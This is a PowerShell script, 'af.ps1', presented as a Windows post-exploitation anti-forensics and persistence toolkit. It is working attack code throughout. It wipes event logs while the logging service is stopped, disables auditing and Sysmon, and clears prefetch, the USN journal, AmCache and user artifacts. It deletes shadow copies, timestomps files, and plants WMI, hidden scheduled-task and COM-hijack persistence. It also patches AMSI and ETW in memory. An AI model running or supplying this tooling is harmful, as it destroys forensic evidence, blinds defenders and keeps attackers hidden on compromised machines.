<#
.SYNOPSIS
  af.ps1 - Windows host anti-forensics and pre-stage toolkit (run as admin).

.DESCRIPTION
  Post-exploitation cleanup plus the pre-stage knobs that make cleanup small.
  Every action is explicit; there is no automatic sweep of the machine.

.EXAMPLE
  .\af.ps1 inventory -Marker '10.0.0.5','implant' -Hours 48
  .\af.ps1 scrub-logs
  .\af.ps1 sweep

.NOTES
  Order of operations matters: delete files first, purge logs last, because
  every filesystem action writes an event of its own.
#>
[CmdletBinding()]
param(
  [Parameter(Position = 0)]
  [ValidateSet('inventory', 'scrub-logs', 'shrink-logs', 'disable-audit', 'clean-user',
               'clean-prefetch', 'clean-usn', 'clean-shadows', 'clean-amcache',
               'timestomp', 'plant-wmi', 'unplant-wmi', 'plant-task', 'unplant-task',
               'plant-com', 'unplant-com', 'patch-amsi', 'patch-etw', 'sweep')]
  [string]$Action = 'inventory',

  [string[]]$Marker = @(),
  [string]$Path,
  [string]$Ref = 'C:\Windows\System32\ntdll.dll',
  [string]$Clsid = '{BCDE0395-E52F-467C-8E3D-C4579291692E}',
  [string]$DllPath,
  [string]$Payload,
  [string]$Name = 'SystemUpdate',
  [string]$TaskName = '\Microsoft\Windows\SystemRestore\SR',
  [int]$Hours = 72,
  [switch]$Dry
)

$ErrorActionPreference = 'Continue'
function Say($m) { Write-Host "[af] $m" }

# ------------------------------------------------------------------ inventory
function Get-Inventory {
  $t = (Get-Date).AddHours(-$Hours)
  $pat = if ($Marker.Count) { $Marker -join '|' } else { $null }

  $chans = 'Security', 'System', 'Application',
    'Microsoft-Windows-PowerShell/Operational',
    'Microsoft-Windows-Sysmon/Operational',
    'Microsoft-Windows-TaskScheduler/Operational',
    'Microsoft-Windows-WMI-Activity/Operational',
    'Microsoft-Windows-CodeIntegrity/Operational',
    'Microsoft-Windows-WinRM/Operational',
    'Microsoft-Windows-Bits-Client/Operational',
    'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational',
    'Microsoft-Windows-SmbClient/Operational'

  foreach ($c in $chans) {
    try { Get-WinEvent -ListLog $c -ErrorAction Stop | Out-Null } catch { continue }
    $evs = Get-WinEvent -FilterHashtable @{ LogName = $c; StartTime = $t } -MaxEvents 600 -ErrorAction SilentlyContinue
    if (-not $evs) { continue }
    if ($pat) {
      $evs = $evs | Where-Object {
        ([string]$_.Message) -match $pat -or ([string]$_.Properties.Value) -match $pat
      }
    }
    if ($evs) {
      Say ("{0}: {1} event(s)" -f $c, @($evs).Count)
      $evs | Select-Object -First 5 | ForEach-Object {
        $m = ([string]$_.Message) -replace '\s+', ' '
        Say ("  {0} id={1} {2}" -f $_.TimeCreated, $_.Id, $m.Substring(0, [Math]::Min(150, $m.Length)))
      }
    }
  }

  Say '-- scheduled tasks outside \Microsoft\'
  Get-ScheduledTask -ErrorAction SilentlyContinue |
    Where-Object { $_.TaskPath -notmatch '^\\Microsoft\\' } |
    Select-Object TaskPath, TaskName, State | Format-Table -AutoSize | Out-String | Write-Host

  Say '-- WMI subscriptions'
  Get-CimInstance -Namespace root/subscription -ClassName __EventFilter -ErrorAction SilentlyContinue |
    Format-List Name, Query
  Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -ErrorAction SilentlyContinue |
    Format-List Name, CommandLineTemplate

  Say '-- services with non-default binaries'
  Get-CimInstance Win32_Service |
    Where-Object { $_.PathName -and $_.PathName -notmatch '^C:\\Windows\\System32' } |
    Select-Object Name, PathName, State | Format-Table -AutoSize | Out-String | Write-Host

  Say '-- Run keys'
  foreach ($k in 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run',
                 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run',
                 'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce') {
    (Get-Item $k -ErrorAction SilentlyContinue).Property | ForEach-Object { Say "  $k :: $_" }
  }

  Say '-- prefetch inside the window'
  Get-ChildItem "$env:SystemRoot\Prefetch\*.pf" -ErrorAction SilentlyContinue |
    Where-Object LastWriteTime -gt $t | Select-Object -First 25 Name, LastWriteTime |
    Format-Table -AutoSize | Out-String | Write-Host
}

# ------------------------------------------------------------------ event logs
function Clear-EventLogs {
  param([switch]$Backup)

  $dir = Join-Path $env:SystemRoot 'System32\winevt\Logs'
  if ($Dry) { Say 'dry: stop eventlog -> delete *.evtx -> start eventlog'; return }

  $stopped = $false
  try {
    Stop-Service eventlog -Force -ErrorAction Stop
    $stopped = $true
  } catch {
    Say "cannot stop eventlog: $($_.Exception.Message)"
  }

  if ($stopped) {
    if ($Backup) {
      New-Item -ItemType Directory "$env:SystemRoot\Temp\evtx-bak" -Force | Out-Null
      Copy-Item "$dir\*.evtx" "$env:SystemRoot\Temp\evtx-bak\" -Force -ErrorAction SilentlyContinue
    }
    Get-ChildItem $dir -Filter *.evtx -ErrorAction SilentlyContinue |
      Remove-Item -Force -ErrorAction SilentlyContinue
    Start-Service eventlog
    Say 'evtx removed while service was stopped (no 1102)'
  } else {
    wevtutil.exe el | ForEach-Object { wevtutil.exe cl $_ 2>$null }
    Say 'fallback wevtutil cl used - Security will contain 1102; prefer shrink or pre-stage'
  }
}

function Set-LogShrink {
  param([int]$MaxKB = 1024)

  $chans = 'Security', 'System', 'Application',
    'Microsoft-Windows-PowerShell/Operational',
    'Microsoft-Windows-Sysmon/Operational',
    'Microsoft-Windows-TaskScheduler/Operational',
    'Microsoft-Windows-WMI-Activity/Operational'

  foreach ($c in $chans) {
    wevtutil.exe sl $c /ms:$($MaxKB * 1024) /rt:true /ab:false /e:true 2>$null | Out-Null
    Say "shrink $c -> ${MaxKB}KB, overwrite, no auto-backup"
  }
}

function Disable-Auditing {
  auditpol.exe /set /category:* /success:disable /failure:disable | Out-Null
  auditpol.exe /set /subcategory:'Logon' /success:enable | Out-Null
  auditpol.exe /set /subcategory:'Logoff' /success:enable | Out-Null

  $ps = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell'
  foreach ($k in @(@('ScriptBlockLogging', 'EnableScriptBlockLogging'),
                   @('ModuleLogging', 'EnableModuleLogging'),
                   @('Transcription', 'EnableTranscripting'))) {
    New-Item "$ps\$($k[0])" -Force | Out-Null
    Set-ItemProperty "$ps\$($k[0])" $k[1] 0
  }

  wevtutil.exe sl 'Microsoft-Windows-Sysmon/Operational' /e:false 2>$null
  'Sysmon', 'ThreatIntelligence' | ForEach-Object { logman.exe stop $_ -ets 2>$null | Out-Null }
  Say 'audit policy and PowerShell logging disabled'
}

# ------------------------------------------------------------------ user artifacts
function Clear-UserArtifacts {
  Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -ErrorAction SilentlyContinue
  Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue

  $ex = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer'
  foreach ($k in 'RunMRU', 'TypedPaths', 'RecentApps', 'RecentDocs') {
    Remove-Item "$ex\$k" -Recurse -Force -ErrorAction SilentlyContinue
  }
  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\*" -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item 'HKCU:\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache' -ErrorAction SilentlyContinue

  if ($Marker.Count) {
    $ua = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist'
    $pat = $Marker -join '|'
    Get-ChildItem $ua -ErrorAction SilentlyContinue | ForEach-Object {
      $counts = Join-Path $_.PSPath 'Count'
      if (Test-Path $counts) {
        (Get-Item $counts).Property | ForEach-Object {
          $plain = -join ($_.ToCharArray() | ForEach-Object {
            $c = [int]$_
            if ($c -ge 65 -and $c -le 90) { [char](65 + (($c - 65 + 13) % 26)) }
            elseif ($c -ge 97 -and $c -le 122) { [char](97 + (($c - 97 + 13) % 26)) }
            else { $_ }
          })
          if ($plain -match $pat) {
            Remove-ItemProperty -Path $counts -Name $_ -ErrorAction SilentlyContinue
            Say "UserAssist removed: $plain"
          }
        }
      }
    }
  }

  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\AutomaticDestinations\*" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\CustomDestinations\*" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:ProgramData\Microsoft\Windows\WER\ReportArchive\*" -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:LOCALAPPDATA\CrashDumps\*" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:TEMP\*" -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:SystemRoot\Temp\*" -Recurse -Force -ErrorAction SilentlyContinue
  Say 'user artifacts cleared'
}

function Clear-Prefetch {
  Remove-Item "$env:SystemRoot\Prefetch\*.pf" -Force -ErrorAction SilentlyContinue
  Remove-Item "$env:SystemRoot\Prefetch\ReadyBoot\*" -Recurse -Force -ErrorAction SilentlyContinue
  Say 'prefetch cleared'
}

function Clear-Usn {
  fsutil.exe usn deletejournal /D C: | Out-Null
  fsutil.exe usn createjournal m=67108864 a=8388608 C: | Out-Null
  Say 'USN journal reset'
}

function Clear-Shadows {
  vssadmin.exe delete shadows /all /quiet | Out-Null
  wbadmin.exe delete catalog -quiet | Out-Null
  Say 'shadow copies and backup catalog deleted'
}

function Clear-AmCache {
  $hive = "$env:SystemRoot\AppCompat\Programs\Amcache.hve"
  if (-not (Test-Path $hive)) { Say 'no amcache hive'; return }

  reg.exe unload HKLM\AFCACHE 2>$null | Out-Null
  reg.exe load HKLM\AFCACHE $hive | Out-Null
  if ($LASTEXITCODE -ne 0) { Say 'amcache hive is in use - skip (handle offline)'; return }

  $root = 'HKLM:\AFCACHE\Root\InventoryApplicationFile'
  $pat = if ($Marker.Count) { $Marker -join '|' } else { '.' }
  if (Test-Path $root) {
    Get-ChildItem $root -ErrorAction SilentlyContinue | ForEach-Object {
      $lp = (Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue).LowerCaseLongPath
      if ($lp -match $pat) {
        Remove-Item $_.PSPath -Recurse -Force -ErrorAction SilentlyContinue
        Say "amcache removed: $lp"
      }
    }
  }
  reg.exe unload HKLM\AFCACHE | Out-Null
}

# ------------------------------------------------------------------ timestomp
function Set-TimeStomp {
  param($Path, $Ref)

  $r = Get-Item $Ref
  $f = Get-Item $Path
  $f.CreationTime = $r.CreationTime
  $f.LastWriteTime = $r.LastWriteTime
  $f.LastAccessTime = $r.LastAccessTime
  Say "stomped $Path -> $($r.LastWriteTime)"
}
# NOTE: this only changes $STANDARD_INFORMATION. The $FILE_NAME attribute in
# the MFT keeps the real timestamps, so $SI vs $FN comparison still detects
# it. Syncing both requires a raw MFT edit (e.g. SetMace).

# ------------------------------------------------------------------ persistence
function Install-WmiPersistence {
  if (-not $Payload) { throw 'need -Payload "<command line>"' }

  $f = Set-WmiInstance -Class __EventFilter -Namespace root\subscription -Arguments @{
    Name           = $Name
    EventNamespace = 'root\cimv2'
    QueryLanguage  = 'WQL'
    Query          = "SELECT * FROM __InstanceModificationEvent WITHIN 300 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240 AND TargetInstance.SystemUpTime < 325"
  }
  $c = Set-WmiInstance -Class CommandLineEventConsumer -Namespace root\subscription -Arguments @{
    Name                = $Name
    CommandLineTemplate = $Payload
    ExecutablePath      = 'C:\Windows\System32\cmd.exe'
  }
  Set-WmiInstance -Class __FilterToConsumerBinding -Namespace root\subscription -Arguments @{
    Filter = $f; Consumer = $c
  } | Out-Null
  Say "WMI persistence '$Name' installed"
}

function Remove-WmiPersistence {
  Get-CimInstance -Namespace root/subscription -ClassName __EventFilter -Filter "Name='$Name'" -ErrorAction SilentlyContinue | Remove-CimInstance
  Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Filter "Name='$Name'" -ErrorAction SilentlyContinue | Remove-CimInstance
  Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -ErrorAction SilentlyContinue |
    Where-Object { $_.Filter -match $Name } | Remove-CimInstance
  Say 'WMI persistence removed'
}

function Install-HiddenTask {
  if (-not $Payload) { throw 'need -Payload' }

  $leaf = Split-Path $TaskName -Leaf
  $folder = Split-Path $TaskName -Parent
  if (-not $folder) { $folder = '\' }
  $folder = $folder.TrimEnd('\') + '\'

  $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Payload))
  $a = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument "-NoProfile -WindowStyle Hidden -NonInteractive -enc $enc"
  $t = New-ScheduledTaskTrigger -AtStartup
  $s = New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
  $p = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest

  Register-ScheduledTask -TaskName $leaf -TaskPath $folder -Action $a -Trigger $t -Settings $s -Principal $p -Force | Out-Null
  Say "task '$TaskName' registered"
}

function Remove-HiddenTask {
  $leaf = Split-Path $TaskName -Leaf
  $folder = Split-Path $TaskName -Parent
  if (-not $folder) { $folder = '\' }
  $folder = $folder.TrimEnd('\') + '\'
  Unregister-ScheduledTask -TaskName $leaf -TaskPath $folder -Confirm:$false -ErrorAction SilentlyContinue
  Say 'task removed'
}

function Install-ComHijack {
  if (-not $DllPath) { throw 'need -DllPath' }

  $k = "HKCU:\Software\Classes\CLSID\$Clsid\InprocServer32"
  New-Item $k -Force | Out-Null
  Set-ItemProperty $k -Name '(default)' -Value $DllPath
  Set-ItemProperty $k -Name 'ThreadingModel' -Value 'Both'
  Say "COM hijack $Clsid -> $DllPath (user context, no admin needed)"
}

function Remove-ComHijack {
  Remove-Item "HKCU:\Software\Classes\CLSID\$Clsid" -Recurse -Force -ErrorAction SilentlyContinue
  Say 'COM hijack removed'
}

# ------------------------------------------------------------------ AMSI / ETW
function Invoke-Patch {
  param([ValidateSet('amsi', 'etw')][string]$What)

  $src = @'
using System;
using System.Runtime.InteropServices;
public static class AFPatch {
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr LoadLibrary(string n);
  [DllImport("kernel32", SetLastError=true)] static extern IntPtr GetProcAddress(IntPtr h, string n);
  [DllImport("kernel32", SetLastError=true)] static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op);
  public static string Patch(string mod, string fn, byte[] b) {
    IntPtr m = LoadLibrary(mod);
    if (m == IntPtr.Zero) return "LoadLibrary failed";
    IntPtr p = GetProcAddress(m, fn);
    if (p == IntPtr.Zero) return "GetProcAddress failed";
    uint old;
    if (!VirtualProtect(p, (UIntPtr)b.Length, 0x40, out old)) return "VirtualProtect failed";
    Marshal.Copy(b, 0, p, b.Length);
    VirtualProtect(p, (UIntPtr)b.Length, old, out old);
    return "patched " + mod + "!" + fn;
  }
  public static string Amsi() { return Patch("amsi.dll", "AmsiScanBuffer", new byte[]{0xB8,0x57,0x00,0x07,0x80,0xC3}); }
  public static string Etw()  { return Patch("ntdll.dll", "EtwEventWrite",  new byte[]{0x33,0xC0,0xC3}); }
}
'@
  Add-Type -TypeDefinition $src -ErrorAction Stop

  if ($What -eq 'amsi') {
    try {
      [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').
        GetField('amsiInitFailed', 'NonPublic,Static').SetValue($null, $true)
      Say 'amsiInitFailed = true'
    } catch { }
    Say ([AFPatch]::Amsi())
  } else {
    Say ([AFPatch]::Etw())
  }
}

# ------------------------------------------------------------------ sweep
function Invoke-Sweep {
  Clear-EventLogs
  Clear-UserArtifacts
  Clear-Prefetch
  Clear-Usn
  Clear-Shadows
  Clear-AmCache
  Say 'sweep done - run inventory again'
}

# ------------------------------------------------------------------ dispatch
switch ($Action) {
  'inventory'      { Get-Inventory }
  'scrub-logs'     { Clear-EventLogs }
  'shrink-logs'    { Set-LogShrink }
  'disable-audit'  { Disable-Auditing }
  'clean-user'     { Clear-UserArtifacts }
  'clean-prefetch' { Clear-Prefetch }
  'clean-usn'      { Clear-Usn }
  'clean-shadows'  { Clear-Shadows }
  'clean-amcache'  { Clear-AmCache }
  'timestomp'      { Set-TimeStomp -Path $Path -Ref $Ref }
  'plant-wmi'      { Install-WmiPersistence }
  'unplant-wmi'    { Remove-WmiPersistence }
  'plant-task'     { Install-HiddenTask }
  'unplant-task'   { Remove-HiddenTask }
  'plant-com'      { Install-ComHijack }
  'unplant-com'    { Remove-ComHijack }
  'patch-amsi'     { Invoke-Patch -What amsi }
  'patch-etw'      { Invoke-Patch -What etw }
  'sweep'          { Invoke-Sweep }
}
